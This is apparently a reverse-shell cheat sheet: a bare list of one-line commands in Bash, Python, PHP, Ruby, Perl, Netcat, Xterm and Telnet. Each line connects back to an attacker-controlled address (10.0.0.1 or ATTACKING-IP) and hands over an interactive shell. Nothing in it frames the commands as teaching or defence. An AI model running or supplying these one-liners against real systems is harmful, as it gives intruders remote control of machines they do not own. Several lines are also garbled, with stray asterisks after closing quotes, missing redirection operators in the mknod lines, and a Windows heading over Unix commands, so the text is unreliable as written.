#  *Bash 
* `bash -i >& /dev/tcp/10.0.0.1/8080 0>&1`

# *Python
* `python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'**`

# *Php
* `php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'**`

# *Ruby
* `ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'**`
# *Perl
* `perl -e 'use Socket;$i="10.0.0.1";$p=1234;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`
# *Perl Windows Reverse Shell
* `perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"ATTACKING-IP:80");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'`
* `perl -e 'use Socket;$i="ATTACKING-IP";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`
***

# *Netcat
* `nc -e /bin/sh 10.0.0.1 1234`
* `/bin/sh | nc 10.0.0.1 1234`
* `rm -f /tmp/p; mknod /tmp/p p && nc 10.0.0.10 1234 0/tmp/p`
# *Xterm
* `xterm -display 10.0.0.1:1`
# *Telnet Reverse Shell
* `rm -f /tmp/p; mknod /tmp/p p && telnet ATTACKING-IP 80 0/tmp/p`
* `telnet ATTACKING-IP 80 | /bin/bash | telnet ATTACKING-IP 443`